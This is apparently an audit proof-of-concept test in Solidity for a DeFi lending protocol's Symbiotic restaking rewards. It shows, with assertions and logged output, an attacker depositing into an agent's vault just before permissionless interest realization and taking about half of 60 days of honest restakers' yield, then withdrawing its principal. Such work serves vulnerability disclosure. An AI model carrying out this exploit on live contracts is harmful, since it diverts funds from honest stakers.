// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.28;

import { DebtToken } from "../../contracts/lendingPool/tokens/DebtToken.sol";
import { IDefaultStakerRewards } from
    "@symbioticfi/rewards/src/interfaces/defaultStakerRewards/IDefaultStakerRewards.sol";
import { TestDeployer } from "../deploy/TestDeployer.sol";
import { Delegation } from "../../contracts/delegation/Delegation.sol";
import { SymbioticNetworkMiddleware } from
    "../../contracts/delegation/providers/symbiotic/SymbioticNetworkMiddleware.sol";
import { FeeConfig, VaultConfig } from "../../contracts/deploy/interfaces/DeployConfigs.sol";

import { MockChainlinkPriceFeed } from "../mocks/MockChainlinkPriceFeed.sol";

import { AccessControl } from "../../contracts/access/AccessControl.sol";
import { SymbioticVaultParams } from "../../contracts/deploy/interfaces/SymbioticsDeployConfigs.sol";
import { SymbioticNetworkAdapterParams } from "../../contracts/deploy/interfaces/SymbioticsDeployConfigs.sol";
import {
    SymbioticNetworkRewardsConfig,
    SymbioticUsersConfig,
    SymbioticVaultConfig
} from "../../contracts/deploy/interfaces/SymbioticsDeployConfigs.sol";
import { ConfigureAccessControl } from "../../contracts/deploy/service/ConfigureAccessControl.sol";
import { ConfigureDelegation } from "../../contracts/deploy/service/ConfigureDelegation.sol";
import { ConfigureOracle } from "../../contracts/deploy/service/ConfigureOracle.sol";
import { DeployImplems } from "../../contracts/deploy/service/DeployImplems.sol";
import { DeployInfra } from "../../contracts/deploy/service/DeployInfra.sol";
import { DeployLibs } from "../../contracts/deploy/service/DeployLibs.sol";
import { DeployVault } from "../../contracts/deploy/service/DeployVault.sol";
import { ConfigureSymbioticOptIns } from
    "../../contracts/deploy/service/providers/symbiotic/ConfigureSymbioticOptIns.sol";
import { DeployCapNetworkAdapter } from "../../contracts/deploy/service/providers/symbiotic/DeployCapNetworkAdapter.sol";
import { DeploySymbioticVault } from "../../contracts/deploy/service/providers/symbiotic/DeploySymbioticVault.sol";
import { ProxyUtils } from "../../contracts/deploy/utils/ProxyUtils.sol";
import { SymbioticAddressbook, SymbioticUtils } from "../../contracts/deploy/utils/SymbioticUtils.sol";
import { FeeAuction } from "../../contracts/feeAuction/FeeAuction.sol";
import { Lender } from "../../contracts/lendingPool/Lender.sol";
import { CapToken } from "../../contracts/token/CapToken.sol";
import { StakedCap } from "../../contracts/token/StakedCap.sol";
import { MockERC20 } from "../mocks/MockERC20.sol";
import { SymbioticTestEnvConfig, TestEnvConfig } from "../deploy/interfaces/TestDeployConfig.sol";
import { VaultConfigHelpers } from "../deploy/service/VaultConfigHelpers.sol";

import { LzAddressbook, LzUtils } from "../../contracts/deploy/utils/LzUtils.sol";
import { ZapAddressbook, ZapUtils } from "../../contracts/deploy/utils/ZapUtils.sol";
import { DeployMocks } from "../deploy/service/DeployMocks.sol";
import { DeployTestUsers } from "../deploy/service/DeployTestUsers.sol";
import { InitTestVaultLiquidity } from "../deploy/service/InitTestVaultLiquidity.sol";
import { InitSymbioticVaultLiquidity } from "../deploy/service/provider/symbiotic/InitSymbioticVaultLiquidity.sol";
import { TimeUtils } from "../deploy/utils/TimeUtils.sol";

import { IERC20Metadata } from "@openzeppelin/contracts/token/ERC20/extensions/IERC20Metadata.sol";
import { Test } from "forge-std/Test.sol";
import { Vm } from "forge-std/Vm.sol";
import { console } from "forge-std/console.sol";


import { IVault } from "@symbioticfi/core/src/interfaces/vault/IVault.sol";

/// LST-H3: a just-in-time deposit into the agent's Symbiotic vault, followed one block later by the
/// permissionless Lender.realizeRestakerInterest, captures a pro-rata share of ALL restaker interest
/// accrued since lastRealizationTime, because the middleware snapshots at block.timestamp-1 and
/// DefaultStakerRewards splits each distribution by activeSharesOfAt(snapshot) with no time weighting.
/// Runs against the real Symbiotic stack on a Sepolia fork.
contract LST_H3_Test is TestDeployer {
    address agent;
    address attacker;
    IVault vault;
    IDefaultStakerRewards rewarder;
    address network;

    function setUp() public {
        _deployCapTestEnvironmentAltRpc();
        _initTestVaultLiquidity(usdVault);
        _initSymbioticVaultsLiquidity(env); // 3 honest restakers x 30,000 WETH, then 28 days

        agent = env.testUsers.agents[1];
        attacker = makeAddr("jit_attacker");
        vault = IVault(symbioticWethVault.vault);
        rewarder = IDefaultStakerRewards(symbioticWethNetworkRewards.stakerRewarder);
        network = env.symbiotic.networkAdapter.network;

        vm.startPrank(env.symbiotic.users.vault_admin);
        _symbioticVaultDelegateToAgent(symbioticWethVault, env.symbiotic.networkAdapter, agent, 20e18);
        vm.stopPrank();
    }

    /// @dev Verbatim copy of TestDeployer._deployCapTestEnvironment; only the Sepolia archive RPC URL is
    /// changed because the hard-coded blastapi endpoint is shut down (HTTP 403). Same fork block 7699085.
    function _deployCapTestEnvironmentAltRpc() internal {
        if (useMockBackingNetwork()) {
            console.log("using MOCK blockchain");
            vm.chainId(11155111);
        } else {
            console.log("using sepolia as the test blockchain");
            // we need to fork the sepolia network to deploy the symbiotic network adapter
            // hardcoding the block number to benefit from the anvil cache
            vm.createSelectFork("https://gateway.tenderly.co/public/sepolia", 7699085);
        }

        (env.users, env.testUsers) = _deployTestUsers();

        /// DEPLOY
        vm.startPrank(env.users.deployer);

        lzAb = _getLzAddressbook();
        symbioticAb = _getSymbioticAddressbook();
        zapAb = _getZapAddressbook();

        env.implems = _deployImplementations();
        env.libs = _deployLibs();
        env.infra = _deployInfra(env.implems, env.users, 1 days);

        env.usdMocks = _deployUSDMocks();
        env.ethMocks = _deployEthMocks();

        env.usdOracleMocks = _deployOracleMocks(env.usdMocks);
        env.ethOracleMocks = _deployOracleMocks(env.ethMocks);

        console.log("deploying usdVault");
        env.usdVault =
            _deployVault(env.implems, env.infra, "Cap USD", "cUSD", env.usdOracleMocks.assets, env.users.insurance_fund);

        console.log("deploying ethVault");
        env.ethVault =
            _deployVault(env.implems, env.infra, "Cap ETH", "cETH", env.ethOracleMocks.assets, env.users.insurance_fund);

        if (useMockBackingNetwork()) {
            console.log("skipping lzperiphery");
        } else {
            console.log("deploying lzperiphery");
            env.usdVault.lzperiphery = _deployVaultLzPeriphery(lzAb, zapAb, env.usdVault, env.users);
            env.ethVault.lzperiphery = _deployVaultLzPeriphery(lzAb, zapAb, env.ethVault, env.users);
        }

        /// ACCESS CONTROL
        console.log("deploying access control");
        vm.startPrank(env.users.access_control_admin);
        _initInfraAccessControl(env.infra, env.users);
        _initVaultAccessControl(env.infra, env.usdVault, env.users);
        _initVaultAccessControl(env.infra, env.ethVault, env.users);

        /// ORACLE
        console.log("deploying oracle");
        vm.startPrank(env.users.oracle_admin);
        _initOracleMocks(env.usdOracleMocks, 1e8, uint256(0.1e27)); // $1.00 with 8 decimals & 10% Annualized in ray decimals
        _initOracleMocks(env.ethOracleMocks, 2600e8, uint256(0.1e27)); // $2600 with 8 decimals & 10% Annualized in ray decimals
        _initVaultOracle(env.libs, env.infra, env.usdVault);
        _initVaultOracle(env.libs, env.infra, env.ethVault);
        for (uint256 i = 0; i < env.usdVault.assets.length; i++) {
            address asset = env.usdVault.assets[i];
            address priceFeed = env.usdOracleMocks.chainlinkPriceFeeds[i];
            _initChainlinkPriceOracle(env.libs, env.infra, asset, priceFeed);
        }
        for (uint256 i = 0; i < env.ethOracleMocks.assets.length; i++) {
            address asset = env.ethOracleMocks.assets[i];
            address priceFeed = env.ethOracleMocks.chainlinkPriceFeeds[i];
            _initChainlinkPriceOracle(env.libs, env.infra, asset, priceFeed);
        }

        console.log("deploying rate oracle");
        vm.startPrank(env.users.rate_oracle_admin);
        for (uint256 i = 0; i < env.usdVault.assets.length; i++) {
            _initAaveRateOracle(env.libs, env.infra, env.usdVault.assets[i], env.usdOracleMocks.aaveDataProviders[i]);
        }
        for (uint256 i = 0; i < env.ethVault.assets.length; i++) {
            _initAaveRateOracle(env.libs, env.infra, env.ethVault.assets[i], env.ethOracleMocks.aaveDataProviders[i]);
        }
        for (uint256 i = 0; i < env.testUsers.agents.length; i++) {
            /// 0.05e27 is 5% per year
            uint256 increment = (i + 1) * 0.0001e27; // Vary the restakers rate by 1% each
            _initRestakerRateForAgent(env.infra, env.testUsers.agents[i], uint256(0.05e27 + increment)); // Restakers rate is annualized in ray
        }

        /// LENDER
        console.log("deploying lender");
        vm.startPrank(env.users.lender_admin);

        FeeConfig memory fee = FeeConfig({
            minMintFee: 0.005e27, // 0.5% minimum mint fee
            slope0: 0, // allow liquidity to be added without fee
            slope1: 0, // allow liquidity to be added without fee to start with
            mintKinkRatio: 0.85e27,
            burnKinkRatio: 0.15e27,
            optimalRatio: 0.33e27
        });

        _initVaultLender(env.usdVault, env.infra, fee);
        _initVaultLender(env.ethVault, env.infra, fee);

        if (useMockBackingNetwork()) {
            vm.startPrank(env.users.middleware_admin);
            address networkMock = _deployDelegationNetworkMock();
            env.symbiotic.networkAdapter.networkMiddleware = networkMock;
            vm.stopPrank();

            _configureMockNetworkMiddleware(env, networkMock);

            for (uint256 i = 0; i < env.testUsers.agents.length; i++) {
                _setMockNetworkMiddlewareAgentCoverage(env, env.testUsers.agents[i], 1_000_000e8);
            }
        } else {
            /// SYMBIOTIC NETWORK ADAPTER
            console.log("deploying symbiotic cap network address");
            env.symbiotic.users.vault_admin = makeAddr("vault_admin");

            console.log("deploying symbiotic network adapter");
            vm.startPrank(env.users.deployer);
            env.symbiotic.networkAdapterImplems = _deploySymbioticNetworkAdapterImplems();
            env.symbiotic.networkAdapter = _deploySymbioticNetworkAdapterInfra(
                env.infra,
                symbioticAb,
                env.symbiotic.networkAdapterImplems,
                SymbioticNetworkAdapterParams({ vaultEpochDuration: 7 days, feeAllowed: 1000 })
            );

            console.log("registering delegation network");
            vm.startPrank(env.users.delegation_admin);
            _registerNetworkForCapDelegation(env.infra, env.symbiotic.networkAdapter.networkMiddleware);

            console.log("access control mgmt");
            vm.startPrank(env.users.access_control_admin);
            _initSymbioticNetworkAdapterAccessControl(env.infra, env.symbiotic.networkAdapter, env.users);

            console.log("registering symbiotic network");
            vm.startPrank(env.users.middleware_admin);
            _registerCapNetwork(symbioticAb, env.symbiotic.networkAdapter);

            console.log("registering agents as operator");
            for (uint256 i = 0; i < env.testUsers.agents.length; i++) {
                vm.startPrank(env.testUsers.agents[i]);
                _agentRegisterAsOperator(symbioticAb);
                _agentOptInToSymbioticNetwork(symbioticAb, env.symbiotic.networkAdapter);
            }

            console.log("init agent delegation for symbiotic network");
            vm.startPrank(env.users.delegation_admin);
            for (uint256 i = 0; i < env.testUsers.agents.length; i++) {
                address agent = env.testUsers.agents[i];
                _addAgentToDelegationContract(env.infra, agent, env.symbiotic.networkAdapter.networkMiddleware);
            }

            console.log("deploying symbiotic WETH vault");
            (SymbioticVaultConfig memory _vault, SymbioticNetworkRewardsConfig memory _rewards) =
                _deployAndConfigureTestnetSymbioticVault(env.ethMocks[0], "WETH");
            _symbioticVaultConfigToEnv(_vault);
            _symbioticNetworkRewardsConfigToEnv(_rewards);

            vm.stopPrank();
        }

        // change  epoch
        _timeTravel(28 days);

        _unwrapEnvToMakeTestsReadable();
        _applyTestnetLabels();

        vm.stopPrank();
    }


    function _claimAll(address who) internal returns (uint256 got) {
        uint256 len = rewarder.rewardsLength(address(usdc), network);
        if (len == 0) return 0;
        uint256 b0 = usdc.balanceOf(who);
        vm.prank(who);
        try rewarder.claimRewards(who, address(usdc), abi.encode(network, type(uint256).max, new bytes[](0))) { }
        catch { }
        got = usdc.balanceOf(who) - b0;
    }

    function _honestClaims() internal returns (uint256 total) {
        for (uint256 i = 0; i < env.testUsers.restakers.length; i++) {
            total += _claimAll(env.testUsers.restakers[i]);
        }
    }

    /// Common prefix: agent borrows, 60 days pass without any realization.
    function _borrowAndWait() internal returns (uint256 backlog) {
        vm.prank(agent);
        lender.borrow(address(usdc), 10_000e6, agent);
        // honest restakers clear any pre-existing distributions so later claims only count this backlog
        _honestClaims();
        _timeTravel(60 days);
        backlog = lender.accruedRestakerInterest(agent, address(usdc));
        console.log("restaker interest accrued over 60 days (USDC 6d)", backlog);
        assertGt(backlog, 0, "no backlog");
    }

    function test_control_no_jit_deposit() public {
        uint256 backlog = _borrowAndWait();
        uint256 rw0 = usdc.balanceOf(address(rewarder));
        vm.warp(block.timestamp + 12);
        vm.roll(block.number + 1);
        uint256 realized = lender.realizeRestakerInterest(agent, address(usdc));
        uint256 gross = usdc.balanceOf(address(rewarder)) - rw0;
        (uint256 distributed,) = rewarder.rewards(address(usdc), network, rewarder.rewardsLength(address(usdc), network) - 1);
        uint256 honest = _honestClaims();
        console.log("[control] realized (gross, incl. admin fee)", realized, gross);
        console.log("[control] distributed to rewarder", distributed);
        console.log("[control] honest restakers claimed", honest);
        assertGe(realized, backlog);
        assertApproxEqAbs(honest, distributed, 3, "honest restakers get (almost) everything");
    }

    function test_jit_deposit_captures_prior_interest() public {
        uint256 backlog = _borrowAndWait();
        uint256 honestShares = vault.activeShares();
        uint256 honestStake = vault.activeStake();
        console.log("honest active stake (WETH wei)", honestStake);

        // Block N: attacker deposits as much WETH as all honest restakers combined (whitelist off, no limit)
        uint256 x = honestStake;
        weth.mint(attacker, x);
        vm.startPrank(attacker);
        weth.approve(address(vault), x);
        (, uint256 mintedShares) = vault.deposit(attacker, x);
        vm.stopPrank();
        uint256 depositTs = block.timestamp;
        console.log("attacker shares / honest shares", mintedShares, honestShares);

        // Block N+1: anyone (the attacker) triggers the permissionless realization
        vm.warp(block.timestamp + 12);
        vm.roll(block.number + 1);
        uint256 rw0 = usdc.balanceOf(address(rewarder));
        vm.prank(attacker);
        uint256 realized = lender.realizeRestakerInterest(agent, address(usdc));
        assertGe(realized, backlog);
        console.log("[jit] realized (gross, incl. admin fee)", realized, usdc.balanceOf(address(rewarder)) - rw0);

        // snapshot used by the middleware is block.timestamp-1, which already includes the deposit
        uint256 len = rewarder.rewardsLength(address(usdc), network);
        (uint256 amt, uint48 ts) = rewarder.rewards(address(usdc), network, len - 1);
        uint256 distributed = amt;
        console.log("distribution amount / snapshot ts / deposit ts", amt, ts, depositTs);
        assertGe(ts, depositTs, "snapshot at/after deposit");
        assertEq(vault.activeSharesOfAt(attacker, ts, ""), mintedShares, "attacker counted in snapshot");

        // attacker claims and immediately requests withdrawal of all its stake
        uint256 stolen = _claimAll(attacker);
        uint256 honest = _honestClaims();
        console.log("[jit] distributed to rewarder", distributed);
        console.log("[jit] attacker claimed (stake age 12s)", stolen);
        console.log("[jit] honest restakers claimed (stake age >88 days)", honest);

        uint256 epochNow = vault.currentEpoch();
        vm.prank(attacker);
        vault.withdraw(attacker, x);
        uint256 unlockAt = vault.currentEpochStart() + 2 * vault.epochDuration();
        console.log("withdraw requested at", block.timestamp);
        console.log("claimable from (end of next epoch)", unlockAt);
        console.log("attacker capital lockup seconds", unlockAt - block.timestamp);

        // cannot claim the withdrawal before the next epoch ends
        vm.warp(unlockAt - 1);
        vm.prank(attacker);
        vm.expectRevert();
        vault.claim(attacker, epochNow + 1);
        vm.warp(unlockAt);
        vm.prank(attacker);
        uint256 back = vault.claim(attacker, epochNow + 1);
        assertEq(back, x, "attacker gets full principal back (no slash happened)");

        // Impact: attacker (12 seconds of stake) takes ~half of 60 days of restaker yield
        assertApproxEqRel(stolen, distributed / 2, 0.001e18, "attacker took ~50%");
        assertApproxEqAbs(stolen + honest, distributed, 4);
        assertLt(honest, distributed * 51 / 100, "honest restakers lost ~half");
    }
}
